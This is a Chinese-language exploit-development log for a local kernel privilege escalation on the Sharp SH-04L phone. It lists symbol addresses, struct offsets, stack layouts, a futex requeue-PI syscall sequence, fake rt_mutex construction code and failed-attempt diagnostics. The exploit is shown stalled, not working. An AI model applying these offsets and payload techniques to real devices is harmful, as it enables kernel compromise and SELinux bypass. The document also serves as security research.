# SH-04L 临时 root —— 已验证数据总表

> 只收录**有实测证据**的数据。推导出来的、未验证的、以及后来被推翻的，单独列在末尾「勘误」。
> 更新时间：2026-11-27 21:50

---

## 0. 环境

| 项 | 值 |
|---|---|
| 设备 | AQUOS R3 SH-04L，SM8150 (Kars) |
| 内核 | `4.14.190-perf #5 SMP PREEMPT` |
| Android | 11，build `03.00.01` |
| SELinux | **Enforcing**（全程未变） |
| 进程 | uid 2000 (shell)，Seccomp 0，`perf_event_paranoid=-1` |
| 受限 | `dmesg`/`pstore`/`kallsyms`/`timer_list`/`vmallocinfo`/`sched_debug` 全部拒绝 |

---

## 1. 内核构建（已验证）

Sharp OSS `SH-04L_030000.tar.gz` → `kernel/msm-4.14` → `kars_defconfig` → 编译成功。

| 产物 | 说明 |
|---|---|
| `build-out/Image.gz` | 可启动 |
| `build-out/vmlinux` | 289 MB，带 DWARF |
| `build-out/System.map` | 符号表 |

必要改动 6 处：`shaudio_sdm845.h` 存根、绕过 `gcc-wrapper.py`、`-fcommon`、`CONFIG_MODVERSIONS=n`、自签名密钥、`vmlinux.lds.S` 的 RTIC 段。

**PI 相关代码与上游 v4.14.190 逐字节相同：**

```
kernel/locking/rtmutex.c            diff = 0
kernel/locking/rtmutex_common.h     diff = 0
include/linux/rtmutex.h             diff = 0
kernel/futex.c                      diff = 0
__sched_setscheduler  239 行        完全一致
rt_mutex_setprio      117 行        完全一致
```

---

## 2. 设备符号表（已验证）

```
boot_b_4.bin (96 MB, Android boot v2)
  → kernel 41.8 MB (原始 arm64 Image, "ARMd")
  → vmlinux-to-elf
  → 125,751 个符号, 基址 0xffffff8008080000
```

`/proc/kallsyms` 对 shell 返回全 0（kptr_restrict），这是唯一途径。

关键符号（未加 slide）：

```
_stext                    0xffffff8008080800
_etext                    0xffffff8009400000   (offset 0x1380000)
_raw_spin_trylock         0xffffff8009256458
_raw_spin_lock_irq        0xffffff80092565c0
_raw_spin_unlock_irq      0xffffff80092566e0
rt_mutex_adjust_prio_chain 0xffffff800813b890
rt_mutex_adjust_pi        0xffffff800813b7e0
do_futex                  0xffffff8008177018
SyS_futex                 0xffffff800817ae08
compat_SyS_futex          0xffffff800817b2c8
SyS_sendmsg               0xffffff8008f773e8   (直接调 ___sys_sendmsg)
___sys_sendmsg            0xffffff8008f77110
```

> 注意：`__sys_sendmsg` (0xffffff8008f77038) 是 `sendmmsg/recvmsg` 的入口，**不是** `SyS_sendmsg` 的中间层。

---

## 3. 结构体偏移（已验证，DWARF + 运行时双向确认）

### rt_mutex_waiter (0x50)

```
tree.rb_node          0x00
tree.rb_right         0x08
tree.rb_left          0x10
tree.__rb_parent_color 0x18
pi_tree...            0x18 (另一套 tree_entry)
task                  0x30
lock                  0x38
prio                  0x40
deadline              0x48
```

### rt_mutex (0x20)

```
wait_lock             0x00
waiters.rb_root       0x08
waiters.rb_leftmost   0x10
owner                 0x18
```

### task_struct (0xf00)

```
dl.deadline           0x438   (1080)
prio                  0xa8    (168)
mm                    0x5a0
cred                  0x800
comm                  0x808
pi_lock               0x8c4   (2244)
pi_waiters            0x8d0   (2256)
pi_top_task           0x8e0   (2272)
pi_blocked_on         0x8e8   (2280)
rt_prio / normal_prio 0x68/0x6c
```

**运行时确认**：perf 寄存器 `x0 = task+0x8c4`、`x26 = task+0x8c4`、`x25 = [task+0x8e8]`。

---

## 4. 内核栈几何（已验证，设备二进制反汇编）

```
el0_svc 入口帧 = 0x140    （异常向量里全是 sub sp,sp,#0x140）
```

设 T = 内核栈顶（= `stack_base + 0x4000`）：

| syscall | 帧链 | 缓冲区 | 位置 |
|---|---|---|---|
| `sendmsg` | SyS 0x90 → ___sys 0x190 | `ctl` = sp+0x10 | **T-0x350** |
| | | `iovstack` = sp+0x38 | T-0x328 |
| | | `address` = sp+0xb8 | **T-0x2a8** |
| `pselect6` | SyS 0xa0 → core_sys_select 0x1c0 | `stack_fds` = sp+0x50 | **T-0x190** ⚠ |

> ⚠ **勘误**：上表 `pselect6` 一行原写作 `T-0x350`，是错的（`T-0x350` 是 `sendmsg` 的 `ctl` 落点）。
> 设备内核反汇编为 `sys_pselect6` 帧 `0xa0`、`core_sys_select` `add x21,sp,#0x50`，
> 正确值 `stack_fds = T-0x190`、`fds.ex = T-0x140`。
> **后果：pselect 载体够不到 `T-0x2a0` 的 `waiter->task`，A 树路线不可行。**
> 完整推导见 [03-pselect-cannot-reach-waiter.md](03-pselect-cannot-reach-waiter.md)。

| `ppoll` | SyS 0x90 → do_sys_poll 0x400 | `stack_pps` | T-0x570 |
| `writev` | SyS 0x10 → do_writev 0x50 → vfs_writev 0xf0 | `iovstack` | ≈T-0x250 |
| `adjtimex` | 单帧 0x120 | `timex` | T-0x258 |
| `futex` (WAIT_REQUEUE_PI) | SyS 0x70 → do_futex 0x1f0 | waiter = sp+0xd0 | **T-0x2d0** |
| `futex` (LOCK_PI) | do_futex 0x1f0 → futex_lock_pi 0x190 | rt_waiter = sp+0x80 | T-0x4b0 |

反汇编佐证（native 分支）：

```
___sys_sendmsg+0x100: 0x77210: add x23, sp, #0x10     ; ctl_buf
___sys_sendmsg+0x118: 0x77218: add x23, sp, #0x10
___sys_sendmsg+0x188: 0x77288: bl __arch_copy_from_user
```

---

## 5. waiter 位置（已验证，多次复现）

```
T                       = sw_T                    （exploit 实测的栈顶）
task->pi_blocked_on     = T - 0x2d0               （perf x25）
waiter->task            = T - 0x2a0
waiter->lock            = T - 0x298
waiter->prio            = T - 0x290
```

---

## 6. ⭐ 载体（已验证生效）

`sendmsg` 的 `address[]` 缓冲区精确覆盖 `waiter->lock`。

| 变量 | `fl` 设定 | 链实测 `x24`(=next_lock) | 结论 |
|---|---|---|---|
| 默认 | T-0x350 (ctl) | T-0x350 | ✅ |
| `SW_LOCK_IOV` | T-0x328 (iovstack) | T-0x328 | ✅ |
| `SW_LOCK_NAME` | T-0x280 (name+0x28) | T-0x280 | ✅ |

**`name[0x10]` 精确落在 `waiter->lock` 上。**

### 打通它必须同时满足三个条件

1. `sendmsg` 协议层返回 EINVAL **不影响** payload —— 地址拷贝在 `copy_msghdr_from_user` 里，早于协议层
2. **载体之后不能有任何系统调用** —— `pr_info`(write)、`nanosleep` 的栈帧会覆盖 `T-0x298`
3. 因此 park 必须是**用户态空转**（`SW_SPIN=1`）

### 载体命令序列（已验证）

```
futex(CMP_REQUEUE_PI) → 返回 EDEADLK(35)      ← 设计如此
futex(WAIT_REQUEUE_PI) → 等满 5 秒 → ETIMEDOUT(110)
sendmsg(fd, &mh, 0)   → 返回 -1 errno=22       ← 但 address 拷贝已发生
```

---

## 7. 链的控制流（已验证，设备二进制反汇编）

`rt_mutex_adjust_pi`（0xffffff800813b7e0）：

```
+0x20  ldr  x8,  [x19, #2280]     ; waiter = task->pi_blocked_on
+0x24  mov  x1,  x0               ; arg1 = task
+0x3c  ldr  x21, [x8, #56]        ; x21 = waiter->lock   ← next_lock
+0x44  bl   _raw_spin_unlock_irqrestore
+0x48  mov  x0,  x19              ; arg0 = task
+0x4c  mov  w1,  wzr              ; arg1 = 0
+0x50  mov  x2,  xzr              ; arg2 = NULL
+0x54  mov  x3,  x21              ; arg3 = next_lock
+0x58  mov  x4,  xzr              ; arg4 = NULL
+0x5c  mov  x5,  x19              ; arg5 = task
+0x78  bl   rt_mutex_adjust_prio_chain
```

`rt_mutex_adjust_prio_chain`（0xffffff800813b890）：

```
+0x0   sub  sp, sp, #0x80
+0x60  add  x26, x19, #0x8c4      ; x26 = &task->pi_lock
+0x64  bl   _raw_spin_lock_irq
+0x6c  ldr  x25, [x19, #2280]     ; x25 = waiter
+0x74  ldr  x8,  [x25, #56]       ; x8 = waiter->lock
+0x78  cmp  x24, x8               ; ★ next_lock == waiter->lock ?
+0x7c  b.ne +0x6f8                ; 不等 → 退出
+0x100 mov  x0,  x24
+0x104 bl   _raw_spin_trylock     ; ★ trylock(x24)
+0x108 cbnz w0,  +0x244           ; 成功 → 跳走
+0x10c bl   _raw_spin_unlock_irq  ; 失败 → 放 pi_lock
+0x110 yield
+0x11c bl   _raw_spin_lock_irq    ; 重新拿 pi_lock
+0x120 ldr  x25, [x19, #2280]     ; 重读 waiter
+0x124 cbnz x25, +0x7c            ; 非空 → 回到 +0x7c（retry）
```

**retry 循环就在 +0x7c ↔ +0x124 之间。**

---

## 8. 真机实测：链卡在哪（已验证）

perf 采样（预装 + `PERF_SAMPLE_CALLCHAIN` + `PERF_SAMPLE_REGS_INTR`）：

```
#1  _raw_spin_unlock_irq+0x1c        (ip)
#2  rt_mutex_adjust_prio_chain+0x1d8 (caller)
#3  rt_mutex_adjust_pi+0x9c
#4  __sched_setscheduler+0x89c
#5  sys_sched_setattr+0x418
```

`+0x1d8` 是 `bl _raw_spin_unlock_irq`（位于 `+0x1d4`）的返回地址，对应**第二次** trylock 失败路径。

**A/B 分桶结果（按 caller 分桶，多次一致）：**

| caller | 含义 | 样本数 |
|---|---|---|
| `text+0xbba68` (chain+0x1d8) | 第二次 trylock 失败 | **128~148** |
| `text+0xbba48` (chain+0x1b8) | 第一次 trylock 失败 | **0** |

**→ 第一次 trylock 永远成功，第二次永远失败。**

---

## 9. L1 / L2 / L3 进度

### 三档构造（`stackwrite.c`）

```c
put64(lock, 0x00, 0);              /* wait_lock = 0 */
if (level >= 2) { rb_root = w0; rb_leftmost = w0; }
if (level >= 3) { owner   = init_task | 1; }
```

### 进度表

| 级别 | 锁内容 | 源码预期 | QEMU | 真机 |
|---|---|---|---|---|
| **L1** | 全零 | trylock 成功 → `!owner` → `return 0` | ✅ 走到 `rtmutex.c:600` 返回 0 | ❌ 自旋，`fire_stop=0`，`calls=1 ok=0` |
| **L2** | +`rb_root/leftmost=w0` | 同 L1（owner 仍 0） | ✅ 同上 | ❌ 自旋 |
| **L3** | +`owner=init_task\|1` | 越过早退 → requeue → `rb_erase` | ✅ 走到 `rt_mutex_dequeue_pi` | ❌ 自旋，`getenforce` 仍 Enforcing |

**三档真机行为完全一致**，全部停在 `chain+0x1d8`。

### 判据定义

| 级别 | 通过的判据 |
|---|---|
| L1 | `sched ret=0`，且不卡死 |
| L2 | 同 L1（验证 `w0` 被正确解析） |
| L3 | `sched ret≠0` 或 `getenforce` 变 `Permissive` |

---

## 10. 已排除的假设（每条都有实验）

| # | 假设 | 实验 | 结果 |
|---|---|---|---|
| 1 | `ctl` 偏移算错 | 反汇编 `add x23, sp, #0x10` | ❌ 偏移正确 |
| 2 | `import_iovec` 失败导致 ctl 没写入 | `SW_IOVLEN=0`（必成功） | ❌ 行为不变 |
| 3 | `wait_lock` 初值决定结果 | `SW_LOCK_LOCKED=1`（=0x10000） | ❌ 与全零完全一致 |
| 4 | 假锁被栈活动覆盖 | 搬进 `name[]`（`SW_LOCK_NAME`） | ❌ `fl` 确认生效 |
| 5 | 采样样本被别的调用点污染 | 加 `CALLCHAIN` + 按 caller 分桶 | ✅ 已解决（A 桶确实为 0） |
| 6 | `sendmsg` 失败 = 载体没生效 | `x24 == fl` 实测 | ❌ 失败不影响 payload |
| 7 | `waiter` 在 `T-0x2c0` | perf 实测 | ❌ 在 `T-0x2d0` |

---

## 11. 工具/流程缺陷（已修，都是真实踩过的）

| # | 缺陷 | 现象 | 修法 |
|---|---|---|---|
| 1 | park 用 `nanosleep` | payload 被系统调用帧冲掉 | 用户态空转（`SW_SPIN=1`） |
| 2 | 载体后打日志 | `write()` 帧覆盖 `T-0x298` | 结果存全局变量，主线程打印 |
| 3 | stdout 块缓冲 | panic 时日志 0 字节 | `setvbuf(_IONBF)` |
| 4 | consumer tid 晚写 | `tid=0`，perf 绑错线程 | tid 作为线程第一件事 |
| 5 | consumer 线程打日志 | 卡在 stdio FILE 锁，`calls=0` | consumer 线程完全不做 I/O |
| 6 | `up` 标志在绑核之后 | `sched_setaffinity` 阻塞导致超时 | `up` 提前，绑核后置 |
| 7 | 采样 `(ip,sp)` 分桶 | 多个调用点混淆 | 按 `cc[2]` 分桶 |
| 8 | PowerShell 改文件 | UTF-8 被按 GBK 破坏 | 只用 `edit` 工具 |

---

## 12. QEMU 实验环境（已跑通）

```
内核   ~/kbuild/qemu-out/vmlinux  (4.14.190 主线, 与设备偏移不同)
镜像   ~/kbuild/lab/Image
initrd ~/kbuild/lab/initramfs.cpio.gz  (init = 静态 C 程序)
QEMU   ~/kbuild/tools/qemu/usr/bin/qemu-system-aarch64
        -M virt -cpu cortex-a72 -smp 2 -m 1G -nic none -s -S
GDB    ~/kbuild/tools/gdbm/usr/bin/gdb-multiarch  (需 LD_LIBRARY_PATH)
```

**注意：QEMU 主线内核的 `task_struct` 偏移比设备小：**

| 字段 | 设备 | QEMU |
|---|---|---|
| `pi_lock` | `0x8c4` | `0x714` |
| `pi_blocked_on` | `0x8e8` | `0x740` |

跨平台对照时必须换算，**不能直接套用寄存器语义**（QEMU 版链用 `x27` 存 `waiter->lock`，设备版用 `x24` 存 `next_lock`）。

---

## 13. 追加（2026-11-27）：A 树稳定性基线、失败形态与判据

### 13.1 `SKIP_CHAIN=1` 是干净的基线（3/3）

`SKIP_CHAIN=1` 时 `punch_consume_go` 恒为 0，链完全不执行。连跑三次，全部干净：

```
pselect returned attempt=1 ret=0 errno=0 calls=0 success=0 delay=50000
pselect route done calls=0 success=0 step=33 errno=0
route: route_done reached, calls=0 success=0
pipe-physrw-summary pid=… done=0 root=0 kaslr=1
```

设备全程存活（`up` 持续增长，load ~0.3–0.4，SELinux 仍 Enforcing）。
`cfi_last_step=33` 是正常出口。

→ **KASLR 泄漏、KernelSnitch 拿页、pselect 路由、三线程编排，全部稳定。**
唯一会出事的就是链执行。

### 13.2 失败形态是**活锁**，不是 oops

放开链之后，日志停在 `consumer: before sched_setattr` 之后再无输出，
且 `pselect` 也不返回（主线程 5 s 后也不再打点）→ 整机卷死。
约 **25–35 s 后**看门狗 panic → 自动重启（约 20–40 s 回来，不需要长按电源键）。

三次独立运行延迟一致。**这决定了判据只能是重启延迟，不能是"崩没崩"。**

| 观测 | 含义 |
|---|---|
| `< 2 s` 立刻 panic | 内核真的解引用了我们布置的指针 → 链走到了 |
| `~25–35 s` 看门狗重启 | 自旋/活锁 → 没走到，或卡在别处 |

### 13.3 运行期旋钮（`util.c: prepare_skb_payload`）

| 变量 | 作用 | 实测效果 |
|---|---|---|
| `SKIP_CHAIN=1` | 不触发 consumer | ✅ 3/3 稳定 |
| `GL_DELTA=<n>` | 覆盖 `SKB_DATA_DELTA` | `0` 与 `-e80` 表现相同 → 说明载荷落点不是本轮的瓶颈 |
| `GL_OWNER0=1` | `fake_lock->owner = 0` | ❌ **完全无效** |
| `GL_W0PRIO=<n>` | 覆盖 fake waiter prio | 未单独测 |
| `GLIDE_LOCK_BUSY=1` | `fake_lock->wait_lock = 1` | ❌ **完全无效** |
| `GL_LOCKBAD=1` | `fake_lock = 0xdead000000000000` | ❌ **没有立刻 panic** |

后三条"无效"合起来只指向一个结论：**内核根本没有读我们布置的这些字段**，
也就是 fd_set 的值没有落到 `waiter->lock` —— 与第 4 节 pselect 的勘误互相印证。


---

# 勘误（曾经写进结论、后来被推翻的）

| 错误结论 | 正确情况 |
|---|---|
| "`SyS_sendmsg` 经 `__sys_sendmsg` 中转，常量偏 0x90" | 直接调 `___sys_sendmsg`，原始常量是对的 |
| "`sendmsg` 载体够不着 `T-0x298`" | 精确覆盖，`name[0x10]` 就是 `waiter->lock` |
| "`nanosleep` park 更安全" | 恰恰相反，它是毁掉 payload 的元凶 |
| "compat 分支能覆盖 waiter" | 差 0xd0，完全不重叠 |
| "`x27` 在设备版是 `waiter->lock`" | 设备版 `x27 = arg4 = NULL`；`waiter->lock` 在 `x25+0x38` |
| "`wait_lock` 上锁后第一次 trylock 应失败" | 实测仍走 B 路径，锁初值不影响 |
